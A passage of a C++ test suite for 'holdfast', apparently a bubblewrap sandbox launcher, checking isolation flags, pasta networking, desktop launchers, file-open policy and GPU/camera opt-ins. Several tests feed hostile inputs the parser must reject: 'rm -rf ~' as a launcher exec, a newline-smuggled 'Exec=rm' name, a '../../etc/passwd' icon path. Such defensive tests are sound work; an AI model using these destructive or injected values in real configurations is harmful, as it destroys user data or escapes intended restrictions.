        wl.env.emplace_back("WAYLAND_DISPLAY", "wayland-0");
        c.display = wl;
        Plan pw = build_plan(p, c);
        CHECK(has_seq(pw.b.args(), {"--bind", "/run/user/1000/wayland-0", "/run/user/1000/wayland-0"}));
        CHECK(has_seq(pw.b.args(), {"--setenv", "WAYLAND_DISPLAY", "wayland-0"}));
        CHECK(!has_seq(pw.b.args(), {"--setenv", "DISPLAY", ":90"}));
        CHECK((pw.b.cmd() == Strings{"sh"}));                                             // no background => command untouched
        c.display->background = "i3";                                                     // what the X11 backend sets for `wm`
        Plan px = build_plan(p, c);
        CHECK(px.b.cmd().size() == 5 && px.b.cmd()[0] == "/bin/sh" && px.b.cmd()[2] == "i3 & exec \"$@\"" && px.b.cmd()[4] == "sh");
        fs::remove_all(d);
    });

    test("xauth file format", [] {
        char tmpl[] = "/tmp/hf-xa-XXXXXX";
        std::string d = mkdtemp(tmpl);
        display::write_xauth(d + "/x", "91", std::string(16, 'A'));
        std::string s = read_file(d + "/x");
        CHECK(s.size() == 2 + 2 + 2 + 2 + 2 + 18 + 2 + 16);
        CHECK((unsigned char)s[0] == 0xff && (unsigned char)s[1] == 0xff);   // FamilyWild
        CHECK(s.substr(6, 2) == "91");
        fs::remove_all(d);
    });

    test("plan: isolation invariants (host mode)", [] {
        char tmpl[] = "/tmp/hf-plan-XXXXXX";
        std::string d = mkdtemp(tmpl);
        User u = fake_user(); u.home = d + "/home"; fs::create_directories(u.home);
        u.runtime_dir = d + "/run";
        Policy pol(u, {});
        Profile p = parse_profile("[profile]\nname=t\ncommand=sh\n[bin]\nallow = sh\n[fs]\nlibs=full\n[home]\nuser=box\n", "t");
        PlanCtx c; c.user = u; c.paths = make_paths(u, "t"); c.paths.data = d + "/data"; c.paths.home = d + "/data/home";
        c.policy = &pol; c.session = d + "/sess"; fs::create_directories(c.session);
        Plan pl = build_plan(p, c);
        const Strings& a = pl.b.args();
        CHECK(has_seq(a, {"--unshare-all"}));
        CHECK(has_seq(a, {"--cap-drop", "ALL"}));
        CHECK(has_seq(a, {"--die-with-parent"}));
        CHECK(has_seq(a, {"--clearenv"}));
        CHECK(!has_seq(a, {"--share-net"}));                       // network none by default
        CHECK(!has_seq(a, {"--ro-bind", "/", "/"}));                // never whole host
        CHECK(!has_seq(a, {"--dev-bind"}));
        CHECK(has_seq(a, {"--ro-bind", c.session.string() + "/passwd", "/etc/passwd"}));
        for (const char* trust : {"/etc/ssl", "/usr/share/ca-certificates", "/etc/pki"})      // CA roots, not just the pointers to them
            if (fs::exists(trust)) CHECK(has_seq(a, {"--ro-bind-try", trust, trust}));
        CHECK(has_seq(a, {"--setenv", "HOME", "/home/box"}));
        CHECK((pl.b.cmd() == Strings{"sh"}));
        // command words are profile data and get $VAR/~/ expansion; a dep's `run` lines are shell, so theirs is literal
        c.command_override = {"/bin/sh", "-c", "ver=x; echo $ver"};
        THROWS(ProfileError, build_plan(p, c));                    // default: an unknown $var is an error (fail closed)
        c.expand_command = false;
        CHECK((build_plan(p, c).b.cmd() == Strings{"/bin/sh", "-c", "ver=x; echo $ver"}));
        c.command_override.clear();
        c.expand_command = true;
        for (size_t i = 0; i + 2 < a.size(); ++i)                   // host /etc/passwd must never be bound
            if (a[i] == "--ro-bind" || a[i] == "--bind") CHECK(a[i + 1] != "/etc/passwd");
        // network on => share-net + resolv.conf; wireguard goes through the same path
        c.network = true;
        Plan pl2 = build_plan(p, c);
        CHECK(has_seq(pl2.b.args(), {"--share-net"}));
        CHECK(has_seq(pl2.b.args(), {"--ro-bind", "/etc/resolv.conf", "/etc/resolv.conf"}));
        CHECK(!has_seq(pl2.b.args(), {"--uid"}));
        CHECK(has_seq(a, {"--ro-bind", "/usr/lib", "/usr/lib"}));    // libs = full above binds the directories
        // libs = minimal: exactly the files resolve_profile_data() took from the OS lock, and none with binaries is an error
        std::string lib = d + "/libfoo.so.1";
        write_file(lib, "x", 0644);
        Profile m = parse_profile("[profile]\nname=t\ncommand=sh\n[bin]\nallow = sh\n[home]\nuser=box\n", "t");
        m.lib_binds = {lib};
        Plan pm = build_plan(m, c);
        CHECK(has_seq(pm.b.args(), {"--ro-bind", fs::canonical(lib).string(), lib}));
        CHECK(!has_seq(pm.b.args(), {"--ro-bind", "/usr/lib", "/usr/lib"}));
        Profile e = parse_profile("[profile]\nname=t\ncommand=sh\n[bin]\nallow = sh\n[home]\nuser=box\n", "t");
        THROWS(ProfileError, build_plan(e, c));
        THROWS(ProfileError, parse_profile("[libs]\nbind = /usr/lib/libc.so.6\n", "t"));   // concrete paths no longer belong in profiles
#ifdef HOLDFAST_HAVE_SECCOMP
        CHECK(pl.seccomp == c.session / "seccomp.bpf" && fs::exists(pl.seccomp));
#endif
        CHECK(has_seq(a, {"--new-session"}));                       // no pty proxy: bwrap starts a new session
        c.pty_proxy = true;                                         // pty proxy: the sandbox's tty is the pty; a second setsid would fail
        CHECK(!has_seq(build_plan(p, c).b.args(), {"--new-session"}));
        c.pty_proxy = false;
        // pasta: its own resolv.conf (a host stub on 127.0.0.x would be unreachable) and a pinned uid/gid
        c.pasta = true;
        Plan pl3 = build_plan(p, c);
        CHECK(has_seq(pl3.b.args(), {"--ro-bind", c.session.string() + "/resolv.conf", "/etc/resolv.conf"}));
        CHECK(has_seq(pl3.b.args(), {"--uid", "1000", "--gid", "1000"}));
        CHECK(read_file(c.session / "resolv.conf") == pasta_resolv_conf());
        c.ssh_agent = c.session / "ssh-agent.sock";
        const Strings with_agent = build_plan(p, c).b.args();
        CHECK(has_seq(with_agent, {"--bind", c.ssh_agent.string(), "/run/user/1000/ssh-agent.sock"}));
        CHECK(has_seq(with_agent, {"--setenv", "SSH_AUTH_SOCK", "/run/user/1000/ssh-agent.sock"}));
        c.ssh_known_hosts = c.session / "known_hosts";
        CHECK(has_seq(build_plan(p, c).b.args(), {"--ro-bind", c.ssh_known_hosts.string(), "/etc/ssh/ssh_known_hosts"}));
        c.ssh_known_hosts.clear();
        c.ssh_agent.clear();
        {
            // clipboard = image: stand-ins first in PATH, the answer dir read-only, the request file the only rw bind
            Profile ci = parse_profile("[profile]\nname=t\ncommand=sh\n[bin]\nallow = sh\n[fs]\nlibs=full\n[clipboard]\nmode=image\n", "t");
            const Strings ca = build_plan(ci, c).b.args();
            CHECK(has_seq(ca, {"--ro-bind", c.session.string() + "/clipbin", "/run/user/1000/holdfast-clip/bin"}));
            CHECK(has_seq(ca, {"--ro-bind", c.session.string() + "/clipimg", "/run/user/1000/holdfast-clip/img"}));
            CHECK(has_seq(ca, {"--bind", c.session.string() + "/clipreq", "/run/user/1000/holdfast-clip/req"}));
            CHECK(has_seq(ca, {"--bind", c.session.string() + "/clip", "/tmp/clip_pipe"}));
            bool first = false;
            for (size_t i = 0; i + 2 < ca.size(); ++i)
                if (ca[i] == "--setenv" && ca[i + 1] == "PATH") first = ca[i + 2].rfind("/run/user/1000/holdfast-clip/bin:", 0) == 0;
            CHECK(first);
            CHECK(fs::exists(c.session / "clipbin" / "wl-paste"));
            Profile co = parse_profile("[profile]\nname=t\ncommand=sh\n[bin]\nallow = sh\n[fs]\nlibs=full\n[clipboard]\nmode=out\n", "t");
            CHECK(!has_seq(build_plan(co, c).b.args(), {"--ro-bind", c.session.string() + "/clipimg", "/run/user/1000/holdfast-clip/img"}));
        }
        Strings pa = pasta_argv("/usr/bin/pasta", {"sh", "-c", "x"});
        CHECK(has_seq(pa, {"-T", "none", "-U", "none"}) && has_seq(pa, {"--no-map-gw"}) && has_seq(pa, {"--", "sh", "-c", "x"}));
        Strings ph = pasta_argv("/usr/bin/pasta", {"sh", "-c", "x"}, {55432, 5432});
        CHECK(has_seq(ph, {"-t", "none", "-u", "none"}) && has_seq(ph, {"-T", "55432,5432", "-U", "none"}));
        CHECK(!has_seq(ph, {"-T", "none"}) && has_seq(ph, {"--no-map-gw"}));
        Strings pp = pasta_argv("/usr/bin/pasta", {"sh", "-c", "x"}, {}, {8090, 8080});
        CHECK(has_seq(pp, {"--host-lo-to-ns-lo", "-t", "127.0.0.1/8090,8080", "-u", "none"}));
        CHECK(!has_seq(pp, {"-t", "none"}) && has_seq(pp, {"-T", "none", "-U", "none"}));
        CHECK(!has_seq(pa, {"--host-lo-to-ns-lo"}) && !has_seq(ph, {"--host-lo-to-ns-lo"}));
        Strings pb = pasta_argv("/usr/bin/pasta", {"sh", "-c", "x"}, {}, {}, {{8090, 45678}});
        CHECK(has_seq(pb, {"-t", "none", "-u", "none"}) && has_seq(pb, {"-T", "8090:45678", "-U", "none"}));
        Strings pe = pasta_argv("/usr/bin/pasta", {"sh", "-c", "x"}, {}, {}, {}, {{45678, 8090}});
        CHECK(has_seq(pe, {"--host-lo-to-ns-lo", "-t", "127.0.0.1/45678:8090", "-u", "none"}) &&
              has_seq(pe, {"-T", "none", "-U", "none"}));
        Strings pbe = pasta_argv("/usr/bin/pasta", {"sh", "-c", "x"}, {55432}, {8090}, {{8080, 45678}}, {{45679, 8090}});
        CHECK(has_seq(pbe, {"--host-lo-to-ns-lo", "-t", "127.0.0.1/8090,45679:8090", "-u", "none"}));
        CHECK(has_seq(pbe, {"-T", "55432,8080:45678", "-U", "none"}));
        fs::remove_all(d);
    });

    test("plan: --clearenv comes before every --setenv (DISPLAY must survive)", [] {
        char tmpl[] = "/tmp/hf-plan-env-XXXXXX";
        std::string d = mkdtemp(tmpl);
        User u = fake_user(); u.home = d + "/home"; fs::create_directories(u.home);
        u.runtime_dir = d + "/run";
        Policy pol(u, {});
        Profile p = parse_profile("[profile]\nname=t\ncommand=sh\n[bin]\nallow = sh\n[fs]\nlibs=full\n[home]\nuser=box\n[env]\nset = FOO=bar\n", "t");
        PlanCtx c; c.user = u; c.paths = make_paths(u, "t"); c.paths.data = d + "/data"; c.paths.home = d + "/data/home";
        c.policy = &pol; c.session = d + "/sess"; fs::create_directories(c.session);
        display::Setup ds;                                                                // what an X11 nested profile gets
        ds.binds.push_back({"/tmp/.X11-unix/X90", "/tmp/.X11-unix/X90", true});
        ds.env.emplace_back("DISPLAY", ":90");
        c.display = ds;
        const Strings a = build_plan(p, c).b.args();
        size_t clear = a.size(), first_set = a.size(), display = a.size();
        for (size_t i = 0; i < a.size(); ++i) {
            if (a[i] == "--clearenv" && clear == a.size()) clear = i;
            if (a[i] == "--setenv") { if (first_set == a.size()) first_set = i; if (i + 1 < a.size() && a[i + 1] == "DISPLAY") display = i; }
        }
        CHECK(clear < a.size() && display < a.size() && first_set < a.size());
        CHECK(clear < first_set && clear < display);                                      // bwrap applies these in order: a later --clearenv would wipe DISPLAY
        CHECK(std::count(a.begin(), a.end(), "--clearenv") == 1);
        CHECK(has_seq(a, {"--setenv", "DISPLAY", ":90"}) && has_seq(a, {"--setenv", "FOO", "bar"}));
        fs::remove_all(d);
    });

    test("profile: [desktop] launcher is opt-in and the title is strict", [] {
        const std::string head = "[profile]\nname=t\ncommand=sh\n[bin]\nallow = sh\n";
        Profile off = parse_profile(head, "t");
        CHECK(!off.desktop_launcher && off.desktop_title.empty());
        Profile on = parse_profile(head + "[desktop]\nlauncher = yes\ntitle = Holdfast: t\n", "t");
        CHECK(on.desktop_launcher && on.desktop_title == "Holdfast: t");
        THROWS(ProfileError, parse_profile(head + "[desktop]\nlauncher = maybe\n", "t"));
        THROWS(ProfileError, parse_profile(head + "[desktop]\nexec = rm -rf ~\n", "t"));
        THROWS(ProfileError, parse_profile(head + "[desktop]\ntitle =\n", "t"));
        THROWS(ProfileError, parse_profile(head + "[desktop]\ntitle = " + std::string(65, 'x') + "\n", "t"));
    });

    test("desktop: entry text is fixed, opt-in only, and refuses unsafe input", [] {
        const std::string head = "[profile]\nname=t\ncommand=sh\n[bin]\nallow = sh\n";
        const Profile off = parse_profile(head, "t");
        THROWS(Error, render_desktop(off, "/opt/holdfast/bin/holdfast"));
        const Profile on = parse_profile(head + "[desktop]\nlauncher = yes\n", "t");
        const std::string t = render_desktop(on, "/opt/holdfast/bin/holdfast");
        CHECK(t.find("\nName=Holdfast: t\n") != std::string::npos);
        CHECK(t.find("\nExec=/opt/holdfast/bin/holdfast run t --no-cwd\n") != std::string::npos);
        CHECK(t.find("MimeType") == std::string::npos);                       // no file argument yet: no MIME claims
        CHECK(t.find("\nTerminal=false\n") != std::string::npos);
        const Profile tty = parse_profile(head + "[desktop]\nlauncher = yes\nterminal = yes\n", "t");
        CHECK(render_desktop(tty, "/opt/holdfast/bin/holdfast").find("\nTerminal=true\n") != std::string::npos);
        THROWS(ProfileError, parse_profile(head + "[desktop]\nterminal = sometimes\n", "t"));
        const Profile md = parse_profile(head + "[desktop]\nlauncher = yes\nmime = text/markdown text/x-markdown\n", "t");
        const std::string mt = render_desktop(md, "/opt/holdfast/bin/holdfast");
        CHECK(mt.find("\nExec=/opt/holdfast/bin/holdfast run t --no-cwd --open=%f\n") != std::string::npos);
        CHECK(mt.find("\nMimeType=text/markdown;text/x-markdown;\n") != std::string::npos);
        THROWS(ProfileError, parse_profile(head + "[desktop]\nmime = text/markdown;x-scheme-handler/http\n", "t"));   // no smuggled entries
        THROWS(ProfileError, parse_profile(head + "[desktop]\nmime = markdown\n", "t"));
        THROWS(ProfileError, parse_profile(head + "[desktop]\nmime =\n", "t"));
        CHECK(t.rfind("# Written by `holdfast desktop`", 0) == 0);            // the marker install/remove rely on
        THROWS(Error, render_desktop(on, "/opt/hold fast/holdfast"));          // not escaped, refused
        const Profile ic = parse_profile(head + "[desktop]\nlauncher = yes\nicon = my-app\n", "t");
        CHECK(ic.desktop_icon == "my-app");
        CHECK(render_desktop(ic, "/opt/holdfast/bin/holdfast", "/opt/holdfast/data/icon/my-app.png")
                  .find("\nIcon=/opt/holdfast/data/icon/my-app.png\nTerminal=false\n") != std::string::npos);
        CHECK(render_desktop(on, "/opt/holdfast/bin/holdfast").find("Icon=") == std::string::npos);
        THROWS(Error, render_desktop(ic, "/opt/holdfast/bin/holdfast", "/icons/a b.png"));      // like Exec=: refused, not escaped
        THROWS(ProfileError, parse_profile(head + "[desktop]\nicon = ../../etc/passwd\n", "t"));  // a name, never a path
        THROWS(ProfileError, parse_profile(head + "[desktop]\nicon = A\n", "t"));
        THROWS(Error, render_desktop(on, "relative/holdfast"));
        Profile bad = on; bad.name = "t\nExec=rm";
        THROWS(Error, render_desktop(bad, "/opt/holdfast/bin/holdfast"));
        CHECK(!profile_dirs("/home/x").empty());
        THROWS(Error, cmd_desktop({"frobnicate"}));
    });

    test("--open: only a plain document of yours is mounted read-write", [] {
        char tmpl[] = "/tmp/hf-file-XXXXXX";
        const std::string d = mkdtemp(tmpl);
        User u; u.uid = getuid(); u.gid = getgid(); u.name = "t"; u.home = d + "/home"; u.runtime_dir = d + "/run";
        fs::create_directories(u.home / "docs"); fs::create_directories(u.home / ".config/autostart");
        fs::create_directories(u.home / ".ssh"); fs::create_directories(u.home / ".local/bin");
        auto mk = [&](const fs::path& f, mode_t m) { write_file(f, "x", m); ::chmod(f.c_str(), m); return f; };
        Policy pol(u, {});
        pol.check_file(mk(u.home / "docs/a.md", 0644));                                         // the normal case
        THROWS(PolicyError, pol.check_file(mk(u.home / "docs/run.sh", 0755)));                   // exec bit
        THROWS(PolicyError, pol.check_file(mk(u.home / ".bashrc", 0644)));                       // dotfile in $HOME
        THROWS(PolicyError, pol.check_file(mk(u.home / ".config/autostart/x.desktop", 0644)));   // run at login
        THROWS(PolicyError, pol.check_file(mk(u.home / ".local/bin/tool", 0644)));
        THROWS(PolicyError, pol.check_file(mk(u.home / ".ssh/config", 0644)));                   // the normal deny list still applies
        fs::create_hard_link(u.home / "docs/a.md", u.home / "docs/b.md");
        THROWS(PolicyError, pol.check_file(u.home / "docs/b.md"));                               // another name for the same file
        fs::create_symlink(u.home / ".ssh/config", u.home / "docs/link.md");
        THROWS(PolicyError, pol.check_file(fs::canonical(u.home / "docs/link.md")));             // a symlink is judged by its target
        THROWS(PolicyError, pol.check_file(u.home / "docs"));                                    // a directory is not a file
        fs::remove_all(d);
    });

    test("profile: camera and screencast are off unless asked for", [] {
        const std::string head = "[profile]\nname=t\ncommand=sh\n[bin]\nallow = sh\n";
        Profile off = parse_profile(head, "t");
        CHECK(off.camera == CameraMode::None && off.screencast == ScreencastMode::None);
        Profile on = parse_profile(head + "[camera]\nmode = v4l2\n[screencast]\nmode = portal\n", "t");
        CHECK(on.camera == CameraMode::V4l2 && on.screencast == ScreencastMode::Portal);
        THROWS(ProfileError, parse_profile(head + "[camera]\nmode = all\n", "t"));
        THROWS(ProfileError, parse_profile(head + "[camera]\ndevice = /dev/video0\n", "t"));
        THROWS(ProfileError, parse_profile(head + "[screencast]\nmode = yes\n", "t"));
        THROWS(ProfileError, parse_profile(head + "[screencast]\ntalk = org.freedesktop.systemd1\n", "t"));
        // the portal shares your real screen: it cannot accompany a private display, or none
        THROWS(ProfileError, validate_profile(on, false));
        on.display = parse_display("[display]\nserver = xephyr\n", "o", "d"); on.display_use = "d";
        THROWS(ProfileError, validate_profile(on, false));
        on.display = parse_display("[display]\nserver = host\n", "o", "d"); on.allow_host_display = true;
        validate_profile(on, false);
    });

    test("profile: camera and screencast can be limited to named instances", [] {
        const std::string text = "[profile]\nname=t\ncommand=sh\n[camera]\nmode = v4l2\ninstances = work\n"
                                 "[screencast]\nmode = portal\ninstances = work calls\n";
        auto run_as = [&](const std::string& instance) {
            Profile p = parse_profile(text, "t");
            RunOptions o;
            if (!instance.empty()) o.instance = instance;
            apply_instance(p, o);
            return p;
        };
        const Profile work = run_as("work"), calls = run_as("calls"), fun = run_as("fun"), def = run_as("");
        CHECK(work.camera == CameraMode::V4l2 && work.screencast == ScreencastMode::Portal);
        CHECK(calls.camera == CameraMode::None && calls.screencast == ScreencastMode::Portal);
        CHECK(fun.camera == CameraMode::None && fun.screencast == ScreencastMode::None);
        CHECK(def.camera == CameraMode::None && def.screencast == ScreencastMode::None);
        THROWS(ProfileError, parse_profile("[camera]\ninstances =\n", "t"));
        THROWS(ProfileError, parse_profile("[camera]\ninstances = ../work\n", "t"));
        THROWS(ProfileError, parse_profile("[screencast]\ninstances = Work\n", "t"));
    });

    test("plan: camera nodes and the filtered session bus enter only when the profile asks", [] {
        char tmpl[] = "/tmp/hf-plan-av-XXXXXX";
        std::string d = mkdtemp(tmpl);
        User u = fake_user(); u.home = d + "/home"; fs::create_directories(u.home);
        u.runtime_dir = d + "/run";
        fs::create_directories(d + "/dev");
        const fs::path cam0 = d + "/dev/video0", cam1 = d + "/dev/video1";
        write_file(cam0, "", 0600); write_file(cam1, "", 0600);
        const std::string head = "[profile]\nname=t\ncommand=sh\n[bin]\nallow = sh\n[fs]\nlibs=full\n";
        const std::string uid = std::to_string(u.uid), bus = "/run/user/" + uid + "/bus";
        Policy pol(u, {});
        PlanCtx c; c.user = u; c.paths = make_paths(u, "t"); c.paths.data = d + "/data"; c.paths.home = d + "/data/home";
        c.policy = &pol; c.session = d + "/sess"; fs::create_directories(c.session);
        c.cameras = {cam0, cam1};
        c.portal_bus = d + "/sess/bus";

        const Strings off = build_plan(parse_profile(head, "t"), c).b.args();           // offered, but the profile did not ask
        CHECK(std::count(off.begin(), off.end(), "--dev-bind") == 0);
        CHECK(!has_seq(off, {"--setenv", "DBUS_SESSION_BUS_ADDRESS", "unix:path=" + bus}));
        CHECK(!has_seq(off, {"--bind", d + "/sess/bus", bus}));

        const Profile on = parse_profile(head + "[camera]\nmode = v4l2\n[screencast]\nmode = portal\n", "t");
        const Plan plan = build_plan(on, c);
        const Strings& a = plan.b.args();
        CHECK(has_seq(a, {"--dev-bind", cam0.string(), cam0.string()}) && has_seq(a, {"--dev-bind", cam1.string(), cam1.string()}));
        CHECK(has_seq(a, {"--bind", d + "/sess/bus", bus}));
        CHECK(has_seq(a, {"--setenv", "DBUS_SESSION_BUS_ADDRESS", "unix:path=" + bus}));
        const auto at = [&](const std::string& w) { return std::find(a.begin(), a.end(), w) - a.begin(); };
        CHECK(at("--dev") < at("--dev-bind") && at("--clearenv") < at("DBUS_SESSION_BUS_ADDRESS"));   // not wiped or hidden
        CHECK(plan.b.pretty().find("--dev-bind " + cam0.string()) != std::string::npos);

        Policy held(u, {cam1.string()});                                                // [fs] deny holds one camera back
        c.policy = &held;
        const Strings h = build_plan(on, c).b.args();
        CHECK(has_seq(h, {"--dev-bind", cam0.string(), cam0.string()}) && !has_seq(h, {"--dev-bind", cam1.string(), cam1.string()}));
        fs::remove_all(d);
    });

    test("profile: GPU access is opt-in, strict, and can be limited to instances", [] {
        const std::string head = "[profile]\nname=t\ncommand=sh\n[bin]\nallow = sh\n";
        Profile off = parse_profile(head, "t");
        CHECK(off.gpu == GpuMode::None);
        Profile on = parse_profile(head + "[gpu]\nmode = amdgpu\n", "t");
        CHECK(on.gpu == GpuMode::Amdgpu && on.gpu_select.empty());
        Profile all = parse_profile(head + "[gpu]\nmode = amdgpu\nselect = all\n", "t");
        CHECK((all.gpu_select == Strings{"all"}));
        Profile some = parse_profile(head + "[gpu]\nmode = amdgpu\nselect = 0 2\n", "t");
        CHECK((some.gpu_select == Strings{"0", "2"}));
        CHECK((some.gpu_select == Strings{"0", "2"}));
        THROWS(ProfileError, parse_profile(head + "[gpu]\nmode = cuda\n", "t"));
        THROWS(ProfileError, parse_profile(head + "[gpu]\ndevices = /dev/kfd\n", "t"));
        THROWS(ProfileError, parse_profile(head + "[gpu]\nmode = amdgpu\nselect = all 0\n", "t"));
        THROWS(ProfileError, parse_profile(head + "[gpu]\nmode = amdgpu\nselect = renderD128\n", "t"));
        THROWS(ProfileError, parse_profile(head + "[gpu]\nselect = 0\n", "t"));              // selection never enables GPU access
        THROWS(ProfileError, parse_profile(head + "[gpu]\nmode = amdgpu\nselect =\n", "t"));
        THROWS(ProfileError, parse_profile(head + "[gpu]\ninstances =\n", "t"));
        THROWS(ProfileError, parse_profile(head + "[gpu]\nmode = amdgpu\n[network]\nmode = host\n", "t"));   // host net needs explicit consent
        const Profile hostnet = parse_profile(head + "[gpu]\nmode = amdgpu\nallow_host_network = yes\n[network]\nmode = host\n", "t");
        CHECK(hostnet.gpu_allow_host_network && hostnet.net == NetMode::Host);
        THROWS(ProfileError, parse_profile(head + "[gpu]\nallow_host_network = yes\n", "t"));                  // needs mode = amdgpu
        THROWS(ProfileError, parse_profile(head + "[gpu]\nmode = amdgpu\nallow_host_network = maybe\n", "t"));
        const std::string limited = head + "[gpu]\nmode = amdgpu\ninstances = work\n";
        Profile work = parse_profile(limited, "t"), home = parse_profile(limited, "t");
        RunOptions ow; ow.instance = "work";
        apply_instance(work, ow);
        apply_instance(home, RunOptions{});
        CHECK(work.gpu == GpuMode::Amdgpu && home.gpu == GpuMode::None);
        // --gpu shares a GPU for one run with a profile that has no [gpu], but never with an instance the profile left out.
        RunOptions og; og.gpu = Strings{"default"};
        THROWS(Error, apply_gpu_option(home, og));
        CHECK(home.gpu == GpuMode::None);
        Profile adhoc = parse_profile(head, "t");
        apply_gpu_option(adhoc, RunOptions{});
        CHECK(adhoc.gpu == GpuMode::None);                                            // no flag, no GPU
        apply_gpu_option(adhoc, og);
        CHECK(adhoc.gpu == GpuMode::Amdgpu);
        validate_profile(adhoc, false);
        Recipe step; step.name = "step";
        CHECK(local_recipe_profile(adhoc, step).gpu == GpuMode::None);                // recipe installs still never see it
        adhoc.net = NetMode::Host;
        THROWS(ProfileError, validate_profile(adhoc, false));                         // GPU + host network stays refused
        User u = fake_user();
        const unsigned long long inf = static_cast<unsigned long long>(RLIM_INFINITY);
        const unsigned long long g64 = 64ull * 1024 * 1024 * 1024;
        CHECK(gpu_host_limit_problem(0, inf, inf, "0\n", "0\n").empty());                 // no memlock policy configured
        CHECK(gpu_host_limit_problem(g64, inf, inf, "0\n", "0\n").empty());               // finite policy below unlimited hard
        CHECK(gpu_host_limit_problem(g64, 8u << 20, 8u << 20, "0\n", "0\n").find("limits.d") != std::string::npos);
        const std::string mmsg = gpu_host_limit_problem(g64, 8u << 20, 8u << 20, "0\n", "0\n");
        CHECK(mmsg.find("ulimit -l unlimited") == std::string::npos);
        CHECK(gpu_host_limit_problem(0, inf, inf, "1\n", "0\n").find("compact_unevictable_allowed=0") != std::string::npos);
        CHECK(gpu_host_limit_problem(g64, inf, inf, "1\n", "0\n").find("compact_unevictable_allowed=0") != std::string::npos);
        char tmpl[] = "/tmp/hf-gpu-XXXXXX";
        const std::string d = mkdtemp(tmpl);
        write_file(d + "/notadev", "", 0600);
        CHECK(!device_accessible_by(u, d + "/notadev"));                              // regular files are never device nodes
        CHECK(find_amd_gpu_devices(d).empty());
        fs::remove_all(d);
    });

    test("gpu: ranking, default-single selection, explicit lists and host config", [] {
        GpuInfo a{"/dev/dri/renderD128", "renderD128", "0000:03:00.0", 24ull << 30};
        GpuInfo b{"/dev/dri/renderD129", "renderD129", "0000:0a:00.0", 1ull << 30};
        GpuInfo c{"/dev/dri/renderD130", "renderD130", "0000:04:00.0", 24ull << 30};
        const auto ranked = rank_amd_gpus({b, a, c});
        CHECK(ranked.size() == 3 && ranked[0].render == "renderD128" && ranked[1].render == "renderD130" && ranked[2].render == "renderD129");
        GpuSelection s; std::string err;
        CHECK(select_amd_gpus(ranked, {}, {}, s, err) && s.gpus.size() == 1 && s.gpus[0].render == "renderD128" && s.automatic);
        CHECK(select_amd_gpus(ranked, {"default"}, {}, s, err) && s.gpus.size() == 1 && s.automatic);
        CHECK(select_amd_gpus(ranked, {"all"}, {}, s, err) && s.gpus.size() == 3 && !s.automatic);
        CHECK(select_amd_gpus(ranked, {"2", "0"}, {}, s, err) && s.gpus.size() == 2 && s.gpus[0].render == "renderD128" && s.gpus[1].render == "renderD129");
        CHECK(select_amd_gpus(ranked, {"renderD130"}, {}, s, err) && s.gpus.size() == 1 && s.gpus[0].render == "renderD130");
        CHECK(select_amd_gpus(ranked, {"0000:0a:00.0"}, {}, s, err) && s.gpus.size() == 1 && s.gpus[0].render == "renderD129");
        CHECK(select_amd_gpus(ranked, {"default"}, {"renderD130"}, s, err) && s.gpus.size() == 1 && s.used_preference && !s.automatic);
        CHECK(select_amd_gpus(ranked, {"default"}, {"all"}, s, err) && s.gpus.size() == 3);
        CHECK(!select_amd_gpus(ranked, {"99"}, {}, s, err) && err.find("not available") != std::string::npos);
        CHECK(!select_amd_gpus(ranked, {"all", "0"}, {}, s, err));
        CHECK(!select_amd_gpus(ranked, {"default"}, {"missing-gpu"}, s, err));               // explicit preference fails closed
        CHECK(select_amd_gpus({}, {}, {}, s, err) && s.gpus.empty());

        char tmpl[] = "/tmp/hf-cfg-XXXXXX";
        const std::string d = mkdtemp(tmpl);
        User u = fake_user(); u.home = d;
        CHECK(load_host_config(u.home).gpu_preferred.empty());                                // missing config = defaults
        HostConfig cfg; cfg.gpu_preferred = {"0000:0a:00.0", "renderD128"}; cfg.memlock_bytes = 64ull << 30;
        save_host_config(u, cfg);
        CHECK(host_config_path(u.home).string() == d + "/.config/holdfast/config");
        CHECK((load_host_config(u.home).gpu_preferred == cfg.gpu_preferred));
        CHECK(load_host_config(u.home).memlock_bytes == cfg.memlock_bytes);
        struct stat st{};
        CHECK(::stat(host_config_path(u.home).c_str(), &st) == 0 && (st.st_mode & 0777) == 0600);
        write_file(host_config_path(u.home), "[gpu]\npreferred = all renderD128\n", 0600);
        THROWS(ProfileError, load_host_config(u.home));
        write_file(host_config_path(u.home), "[gpu]\nbogus = 1\n", 0600);
        THROWS(ProfileError, load_host_config(u.home));
        write_file(host_config_path(u.home), "[other]\nx = y\n", 0600);
        THROWS(ProfileError, load_host_config(u.home));
        write_file(host_config_path(u.home), "[limits]\nmemlock = 32G\n", 0600);
        CHECK(load_host_config(u.home).memlock_bytes == (32ull << 30));
        write_file(host_config_path(u.home), "[limits]\nmemlock = 32G\nmemlock = 16G\n", 0600);
        THROWS(ProfileError, load_host_config(u.home));
        write_file(host_config_path(u.home), "[limits]\nmemlock = 0\n", 0600);
        THROWS(ProfileError, load_host_config(u.home));
        write_file(host_config_path(u.home), "[limits]\nbogus = 1\n", 0600);
        THROWS(ProfileError, load_host_config(u.home));
        save_host_config(u, HostConfig{});
        CHECK(load_host_config(u.home).gpu_preferred.empty() && load_host_config(u.home).memlock_bytes == 0);
        fs::remove_all(d);
    });

    test("plan: GPU device nodes enter only when the profile opts in", [] {
        char tmpl[] = "/tmp/hf-plan-gpu-XXXXXX";
        std::string d = mkdtemp(tmpl);
        User u = fake_user(); u.home = d + "/home"; fs::create_directories(u.home);
        u.runtime_dir = d + "/run";
        const fs::path kfd = d + "/dev/kfd", render = d + "/dev/dri/renderD128", card = d + "/dev/dri/card0";
        fs::create_directories(d + "/dev/dri");
        write_file(kfd, "", 0600); write_file(render, "", 0600); write_file(card, "", 0600);
        const std::string head = "[profile]\nname=t\ncommand=sh\n[bin]\nallow = sh\n[fs]\nlibs=full\n";
        Policy pol(u, {});
        PlanCtx c; c.user = u; c.paths = make_paths(u, "t"); c.paths.data = d + "/data"; c.paths.home = d + "/data/home";
        c.policy = &pol; c.session = d + "/sess"; fs::create_directories(c.session);
        c.gpu_devices = {kfd, render};
        const Strings off = build_plan(parse_profile(head, "t"), c).b.args();
        CHECK(std::count(off.begin(), off.end(), "--dev-bind") == 0);
        const Plan on = build_plan(parse_profile(head + "[gpu]\nmode = amdgpu\n", "t"), c);
        const Strings& a = on.b.args();
        CHECK(has_seq(a, {"--dev-bind", kfd.string(), kfd.string()}));
        CHECK(has_seq(a, {"--dev-bind", render.string(), render.string()}));
        CHECK(!has_seq(a, {"--dev-bind", card.string(), card.string()}));             // never a DRM card node
        CHECK(!has_seq(a, {"--ro-bind", "/sys", "/sys"}) && !has_seq(a, {"--bind", "/sys", "/sys"}));   // never all of host sysfs
